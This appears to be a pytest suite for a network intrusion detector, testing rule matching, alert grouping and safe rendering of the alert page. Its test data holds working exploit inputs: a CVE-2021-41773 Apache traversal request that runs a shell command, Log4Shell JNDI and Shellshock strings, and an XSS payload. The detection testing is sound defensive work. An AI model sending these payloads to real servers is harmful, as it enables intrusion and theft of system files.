"""From what the rules find to alerts: every known attack is noticed, and harmless visitors aren't."""

import base64
import gzip
import json
import os
import pathlib
import re
import sqlite3
import threading

import pytest
from fastapi.testclient import TestClient
from handmade import pcap, speak

from detector import known, memory
from detector.language import Reader
from detector.model import Model
from detector.page import make_app
from detector.rules import Rules, Talk
from detector.store import Store
from detector.text import web_request
from detector.watch import RULES, Detector, Sensor

RECORDINGS = pathlib.Path(__file__).parent / "recordings"
ATTACKS = {
    int(number): base64.b64decode(text)
    for number, text in json.loads((RECORDINGS / "known-attacks.json").read_text()).items()
}
OLD_SERVER = b"HTTP/1.1 200 OK\r\nContent-Length: %d\r\n\r\n%s"
PASSWORDS = b"root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n"
APACHE = b"POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1\r\nHost: server\r\nContent-Length: 8\r\n\r\necho; id"
NOT_FOUND = b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n"


@pytest.fixture(scope="module")
def rules():
    return Rules().load(RULES)


@pytest.fixture(scope="module")
def model():
    return Model()


def page(text):
    return OLD_SERVER % (len(text), text)


@pytest.fixture
def watch(rules, model, tmp_path, monkeypatch):
    """Sends packets through the whole detector, and returns the store with the alerts."""
    monkeypatch.setattr(memory, "sample", lambda: False)  # nothing here should happen by chance

    def through(packets):
        rules.start_over()
        store, said = Store(tmp_path / "test.db"), []
        sensor = Sensor(Detector(model, rules), store, "test", said.append)
        sensor.recording(pcap(packets))
        return store, said

    return through


def test_every_rule_notices_its_attack(rules):
    attacks = [rule for rule in rules.all.values() if re.match(r"CVE-\d+-\d+ attack", rule.message)]
    assert len(attacks) == len(ATTACKS) > 450
    for rule in attacks:
        message, _, _ = web_request(bytearray(ATTACKS[rule.sid]), 0, True)
        found = {one.sid for one in rules.check(message, Talk(bytes(4), 1, bytes(4), 80, 0.0))}
        assert rule.sid in found, rule.message
        assert known.meaning(rule) == "exploit"
        assert known.cves(rule) == [rule.message.split()[0]]


@pytest.mark.parametrize(
    "name", ["0-ordinary-day", "2-attack-on-the-website", "3-password-guessing", "5-denial-of-service"]
)
def test_the_rules_are_silent_about_everything_else(name, rules, model, tmp_path):
    detector = Detector(model, rules)
    sensor = Sensor(detector, Store(tmp_path / "test.db"), name, lambda text: None)
    with gzip.open(RECORDINGS / f"{name}.pcap.gz") as file:
        sensor.recording(file)
    assert not any(sensor.raised[kind] for kind in known.GROUPS)


def test_the_attack_in_the_lab(rules, model, tmp_path):
    """One of the five weaknesses is really there. Without the rules, nobody notices."""
    for some, alerts in ((rules, 1), (None, 0)):
        store = Store(tmp_path / f"{alerts}.db")
        sensor = Sensor(Detector(model, some), store, "test", lambda text: None)
        with gzip.open(RECORDINGS / "6-known-weaknesses.pcap.gz") as file:
            sensor.recording(file)
        assert len(store.alerts()) == sum(sensor.raised.values()) == alerts
        if alerts:
            assert store.alerts()[0]["urgent"] == 3
            assert store.alerts()[0]["detail"].endswith("CVE-2021-41773 worked on port 8080.")
            findings = store.alert(1)["findings"]
            assert findings[-2]["trick"] == "10.20.0.10 called 10.20.0.30, port 8001", "the last attack was blind"
            assert {one["server"] for one in findings} == {"Apache/2.4.72 (Debian)", "Apache/2.4.49 (Unix)"}


@pytest.mark.parametrize(
    ("attack", "trick"),
    [
        (
            b"GET / HTTP/1.1\r\nHost: a\r\nX-Id: 1\r\nX-Api: ${jndi:ldap://b/c}\r\nX-No: 2\r\n\r\n",
            "x-api: ${jndi:ldap://b/c}",
        ),
        (
            b"GET /cgi-bin/a HTTP/1.1\r\nHost: a\r\nUser-Agent: () { :; }; /bin/id\r\n\r\n",
            "User-Agent: () { :; }; /bin/id",
        ),
        (
            b"POST /login HTTP/1.1\r\nHost: a\r\nContent-Length: 21\r\n\r\nname=${jndi:ldap://b}",
            "in the body: name=${jndi:ldap://b}",
        ),
        (APACHE, ""),  # the address of the page shows it already
    ],
)
def test_where_the_trick_was(watch, attack, trick):
    store, _ = watch(speak([(False, attack), (True, NOT_FOUND)]))
    assert trick in {one["trick"].replace("X-Api", "x-api") for one in store.alert(1)["findings"]}


def test_an_attack_that_works(watch):
    store, said = watch(speak([(False, APACHE), (True, page(b"uid=1(daemon) gid=1(daemon)\n" + PASSWORDS))], port=8080))
    (alert,) = store.alerts()
    assert (alert["kind"], alert["urgent"], alert["connections"]) == ("exploit", 3, 1)
    assert alert["detail"] == "10.0.0.5 attacked port 8080 (web) of 10.0.0.80: CVE-2021-41773. It worked."
    findings = store.alert(alert["id"])["findings"]
    assert {one["title"] for one in findings if one["worked"]} == {
        "The attack worked: the server ran a command, and the answer says as which user",
        "The attack worked: the answer has the file with all users",
    }
    first = next(one for one in findings if one["cve"])
    assert first["asked"] == "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh at server"
    assert (first["answer"], first["technique"], first["exploited"], first["ransomware"]) == (
        "200 OK",
        "T1190",
        "2021-11-03",
        1,
    )
    assert len(said) == 1


def test_a_server_that_says_no(watch):
    store, _ = watch(speak([(False, APACHE), (True, NOT_FOUND)]))
    (alert,) = store.alerts()
    assert alert["urgent"] == 1
    assert alert["detail"].endswith("CVE-2021-41773. The server refused it.")


def test_many_attacks_are_one_alert(watch):
    some = [ATTACKS[number] for number in sorted(ATTACKS)[::25]]
    packets = [
        p
        for i, one in enumerate(some)
        for p in speak([(False, one), (True, NOT_FOUND)], 1000 + i, source_port=40000 + i)
    ]
    packets += speak([(False, APACHE), (True, page(PASSWORDS))], 1100, port=8080, source_port=41000)
    store, said = watch(packets)
    alert = next(one for one in store.alerts() if one["kind"] == "exploit")
    assert alert["connections"] == len(some) + 1
    assert alert["urgent"] == 3
    assert alert["detail"].endswith("CVE-2021-41773 worked on port 8080.")
    assert len([text for text in said if "known weakness" in text]) == 2  # when it began, and when one worked


def test_the_same_words_without_an_attack_are_harmless(watch):
    question = b"GET /help/linux.html HTTP/1.1\r\nHost: server\r\n\r\n"
    store, _ = watch(speak([(False, question), (True, page(b"The file looks like this: " + PASSWORDS))]))
    assert store.alerts() == []


@pytest.mark.parametrize("until", [None, "1970-01-02"])
def test_a_verdict_counts_for_the_same_attacker(watch, until):
    store, _ = watch(speak([(False, APACHE), (True, NOT_FOUND)]))
    store.decide(1, "harmless", "our own test", until)
    store, _ = watch(speak([(False, APACHE), (True, NOT_FOUND)], 9000))
    assert [alert["verdict"] for alert in store.alerts()] == ["harmless" if until else None, "harmless"]


def test_the_same_attacker_tries_something_else(watch):
    """The person has judged a test for one weakness, and not every weakness that this computer may try later."""
    store, _ = watch(speak([(False, APACHE), (True, NOT_FOUND)]))
    store.decide(1, "harmless", "our own test", "1970-01-02")
    other = next(one for one in ATTACKS.values() if b"CVE" not in one and one.startswith(b"GET") and b"cgi" not in one)
    store, _ = watch(speak([(False, other), (True, NOT_FOUND)], 9000))
    latest, first = store.alerts()
    assert first["verdict"] == "harmless" and latest["verdict"] is None and latest["thing"] == first["thing"]
    assert store.before(latest["id"])["news"][0].startswith("this is new: ")


def community(title, more, classtype, severity="Major", confidence="High"):
    about = f"confidence {confidence}, signature_severity {severity}"
    return f'alert tcp any any -> any any (msg:"{title}"; {more} classtype:{classtype}; metadata:{about}; sid:2000001;)'


CHECKIN = community("ET MALWARE AsyncRAT Checkin", 'content:"hello bot";', "command-and-control")
SOMETHING = community("ET INFO Something", 'content:"x";', "trojan-activity")


def test_harmless_only_counts_as_long_as_nothing_worked(watch):
    """The company's own test was harmless as long as the server refused it. Now one of its attacks works."""
    store, _ = watch(speak([(False, APACHE), (True, NOT_FOUND)]))
    store.decide(1, "harmless", "our own test", "1970-01-02")
    store, _ = watch(speak([(False, APACHE), (True, page(PASSWORDS))], 9000))
    assert [(alert["urgent"], alert["verdict"]) for alert in store.alerts()] == [(3, None), (1, "harmless")]


def test_somebody_judged_it_before_it_got_worse(model, rules, tmp_path):
    store = Store(tmp_path / "worse.db")
    sensor = Sensor(Detector(model, rules), store, "test", lambda text: None)
    sensor.recording(pcap(speak([(False, APACHE), (True, NOT_FOUND)], 1000)))
    store.decide(1, "harmless", "our own test", "1970-01-02")
    sensor.recording(pcap(speak([(False, APACHE), (True, page(PASSWORDS))], 1010, source_port=3)))
    ((alert,), note) = store.alerts(), "our own test"
    assert (alert["urgent"], alert["verdict"], alert["note"]) == (3, None, note)


def test_a_crowd_of_attackers(watch):
    """Thirty infected computers try the same thing, and it works for one of the last."""
    packets = []
    for i in range(30):
        words = [(False, APACHE), (True, page(PASSWORDS) if i == 27 else NOT_FOUND)]
        packets += speak(words, 1000 + i, source=f"203.0.113.{i}")
    store, _ = watch(packets)
    alerts = store.alerts()
    assert len(alerts) == 11
    (crowd,) = [alert for alert in alerts if alert["urgent"] == 3]
    assert crowd["detail"].startswith("20 addresses attacked port 80 (web) of 10.0.0.80 20 times")
    assert crowd["detail"].endswith("CVE-2021-41773 worked for 203.0.113.27.")


def test_hints_dont_fill_the_disk(model, tmp_path, monkeypatch):
    monkeypatch.setattr("detector.watch.HINTS", 50)
    made = Rules()
    made.add([SOMETHING])
    made.prepare()
    packets = [p for i in range(200) for p in speak([(False, b"x")], 1000 + i, source=f"10.1.0.{i}")]
    store = Store(tmp_path / "test.db")
    Sensor(Detector(model, made), store, "test", lambda text: None).recording(pcap(packets))
    with store.open() as database:
        assert database.execute("SELECT count(*) FROM findings").fetchone()[0] == 50


# The page


def open_page(store, path):
    return TestClient(make_app(store.path), base_url="http://localhost:8090").get(path).text


@pytest.mark.parametrize(
    ("answer", "urgent", "end"),
    [
        (page(PASSWORDS), 3, "CVE-2021-41773 worked."),
        (page(b"hello"), 2, "It is not clear whether one of them worked."),
        (NOT_FOUND, 1, "The server refused all of them."),
    ],
)
def test_the_one_that_matters_cannot_hide_behind_hundreds_that_fail(watch, answer, urgent, end):
    unusual = b"/cgi-bin/", b"chunked"  # the second is about answers that nobody can assign to a request
    others = [attack for attack in ATTACKS.values() if not any(word in attack for word in unusual)]
    said = [[(False, attack), (True, NOT_FOUND)] for attack in others[:300]]
    said.insert(250, [(False, APACHE), (True, answer)])
    packets = [packet for i, words in enumerate(said) for packet in speak(words, 1.8e9 + i, source_port=20000 + i)]
    store, _ = watch(packets)
    (alert,) = [alert for alert in store.alerts() if alert["kind"] == "exploit"]
    assert alert["urgent"] == urgent and alert["detail"].endswith(end)
    assert f"attacked port 80 (web) of 10.0.0.80 {len(said)} times in" in alert["detail"]
    kept = store.alert(alert["id"])["findings"]
    assert 200 <= len(kept) <= 400, "a flood must not fill the disk"
    assert len(alert["reasons"]["weaknesses"]) > 250, "but every weakness is named"
    text = open_page(store, f"/alert/{alert['id']}")
    assert "Only 40 are shown here" in text
    assert ("The attack worked: the answer has the file with all users" in text) == (urgent == 3)
    if urgent == 3:
        first = text.split("<tbody>")[1].split("</tr>")[0]
        assert "CVE-2021-41773" in first, "a person has to see this one first"


def test_the_page_of_an_attack_that_worked(watch):
    store, _ = watch(speak([(False, APACHE), (True, page(PASSWORDS))]))
    text = open_page(store, "/alert/1")
    assert "CVE-2021-41773. It worked." in text
    assert 'href="https://nvd.nist.gov/vuln/detail/CVE-2021-41773"' in text
    assert "On CISA's list since November 2021, and used for ransomware" in text.replace("&#39;", "'")
    assert "The attack worked: the answer has the file with all users" in text
    assert 'href="https://attack.mitre.org/techniques/T1003/008/"' in text
    assert "The same means 10.0.0.5 and port 80 of 10.0.0.80, with nothing new in it." in text
    text = open_page(store, "/")
    assert "One alert is waiting" in text and "Look at it now" in text and "CVE-2021-41773" in text


def test_an_attacker_can_write_nothing_into_the_page(watch):
    """The page shows what the attacker has sent, and a person opens it."""
    evil = b"<script>alert(1)</script>\"onmouseover='x'\x00\xff"
    attack = (
        b"GET /cgi-bin/.%2e/.%2e/"
        + evil
        + b" HTTP/1.1\r\nHost: "
        + evil
        + b"\r\nX: ${jndi:ldap://"
        + evil
        + b"}\r\n\r\n"
    )
    store, _ = watch(speak([(False, attack), (True, b"HTTP/1.1 200 " + evil + b"\r\nContent-Length: 0\r\n\r\n")]))
    for path in ("/", "/alert/1"):
        text = open_page(store, path)
        assert "CVE-2021-44228" in text
        assert "<script>alert" not in text and '"onmouseover' not in text and "\x00" not in text


def test_splunk_gets_it_again_if_it_gets_worse(watch, model, rules, tmp_path):
    store = Store(tmp_path / "again.db")
    sensor = Sensor(Detector(model, rules), store, "test", lambda text: None)
    sensor.recording(pcap(speak([(False, APACHE), (True, NOT_FOUND)], 1000)))
    ((first,), later) = store.unsent(1e9), 1e9
    store.sent(first["id"])
    assert store.unsent(later) == []
    sensor.recording(pcap(speak([(False, APACHE), (True, NOT_FOUND)], 1010, source_port=2)))
    assert store.unsent(later) == []
    sensor.recording(pcap(speak([(False, APACHE), (True, page(PASSWORDS))], 1020, source_port=3)))
    ((again,), before) = store.unsent(later), first["urgent"]
    assert (again["id"], before, again["urgent"]) == (first["id"], 1, 3)


def community_rule_file(folder, rules):
    folder.mkdir(exist_ok=True)
    (folder / "some.rules").write_text("\n".join(rules))


def test_new_rules_while_the_sensor_runs(model, tmp_path):
    folder = tmp_path / "rules"
    community_rule_file(folder, [SOMETHING])
    said = []
    sensor = Sensor(Detector(model, Rules().load(folder)), Store(tmp_path / "test.db"), "test", said.append)
    sensor.look_for_rules(threading.Lock())
    assert sensor.reading is None
    community_rule_file(folder, [SOMETHING, CHECKIN.replace("sid:2000001", "sid:2000002")])
    os.utime(folder / "some.rules", (1, 1))  # it is another file now, even if the clock is slow
    sensor.look_for_rules(threading.Lock())
    sensor.reading.join()
    assert said == ["The rules have changed. Now there are 2 for known attacks."]
    sensor.recording(pcap(speak([(False, b"hello bot")], target="192.0.2.1", port=4444)))
    assert [alert["kind"] for alert in sensor.store.alerts()] == ["malware"]


def test_a_database_of_the_first_version(watch, tmp_path):
    """It had no rules, and didn't say how urgent an alert is."""
    old = sqlite3.connect(tmp_path / "test.db")
    old.execute(
        """CREATE TABLE alerts (id INTEGER PRIMARY KEY, kind TEXT, thing TEXT, source TEXT, target TEXT, port INTEGER,
        first_seen REAL, last_seen REAL, raised REAL, connections INTEGER, score REAL, detail TEXT, reasons TEXT,
        verdict TEXT, note TEXT, sent REAL)"""
    )
    old.execute(
        "INSERT INTO alerts VALUES (1, 'scan', 'x', 'a', 'b', 0, 1, 2, 3, 4, 1, 'Old one', '{}', NULL, NULL, 5)"
    )
    old.commit()
    old.close()
    store, _ = watch(speak([(False, APACHE), (True, NOT_FOUND)]))
    assert [(alert["kind"], alert["urgent"]) for alert in store.alerts()] == [("exploit", 1), ("scan", 2)]
    assert "Old one" in open_page(store, "/alert/1")


# What the rules of the community mean


COMMUNITY = [
    (CHECKIN, "malware"),
    (SOMETHING, None),
    (community("ET WEB_SERVER PHP Code in Request", 'flow:to_server; content:"x";', "trojan-activity"), "exploit"),
    (community("ET PHISHING Fake Bank", 'content:"x";', "credential-theft", "Critical"), "phishing"),
    (community("ET WEB_CLIENT Exploit", 'flow:to_client; content:"x";', "attempted-user"), "trap"),
    (community("ET WEB_CLIENT Maybe", 'flow:to_client; content:"x";', "attempted-user", confidence="Medium"), None),
    (community("ET CNC Known Server group 1", "", "trojan-activity"), "listed"),
    (community("ET MALWARE Maybe", 'content:"x";', "trojan-activity", confidence="Low"), None),
    (community("ET MALWARE Small", 'content:"x";', "trojan-activity", severity="Informational"), None),
    ('alert tcp any any -> any any (msg:"Mine"; content:"x"; classtype:misc-activity; sid:1;)', None),
]


@pytest.mark.parametrize(("line", "kind"), COMMUNITY)
def test_what_the_rules_of_the_community_mean(line, kind):
    assert known.meaning(Reader().rule(line)) == kind


def test_an_infected_computer_is_one_alert(model, tmp_path):
    made = Rules()
    made.add([CHECKIN, SOMETHING.replace("sid:2000001", "sid:2000002")])
    made.prepare()
    packets = []
    for i in range(3):
        call = {"target": f"192.0.2.{i}", "port": 4444, "source_port": 4000 + i}
        packets += speak([(False, b"xx hello bot xx")], 1000 + i * 20, **call)
    store = Store(tmp_path / "test.db")
    Sensor(Detector(model, made), store, "test", lambda text: None).recording(pcap(packets))
    alert = next(one for one in store.alerts() if one["kind"] == "malware")
    talked, known_as = alert["detail"].split(". ", 1)
    assert talked == "10.0.0.5 talked with 3 addresses, such as 192.0.2.0, 3 times in 40 s"
    assert known_as == "A rule knows this as malware: AsyncRAT Checkin."
    assert (alert["urgent"], alert["thing"]) == (3, "malware rule 2000001 on 10.0.0.5")
    assert [hint["title"] for hint in store.alert(alert["id"])["hints"]] == ["Something"]


def test_without_rules_nothing_is_read(model):
    detector = Detector(model)
    for when, data in speak([(False, APACHE), (True, page(PASSWORDS))]):
        detector.meter.add(when, data, len(data))
    connections = detector.meter.finished(everything=True)
    detector.hear()
    assert connections[0].text is None and detector.know(everything=True) == []


def test_a_mistake_in_reading_does_not_stop_the_sensor(rules, model, monkeypatch):
    detector = Detector(model, rules)
    monkeypatch.setattr(rules, "check", lambda *_: 1 / 0)
    for when, data in speak([(False, APACHE)]):
        detector.meter.add(when, data, len(data))
    detector.hear()
    assert detector.listener.failed == 1
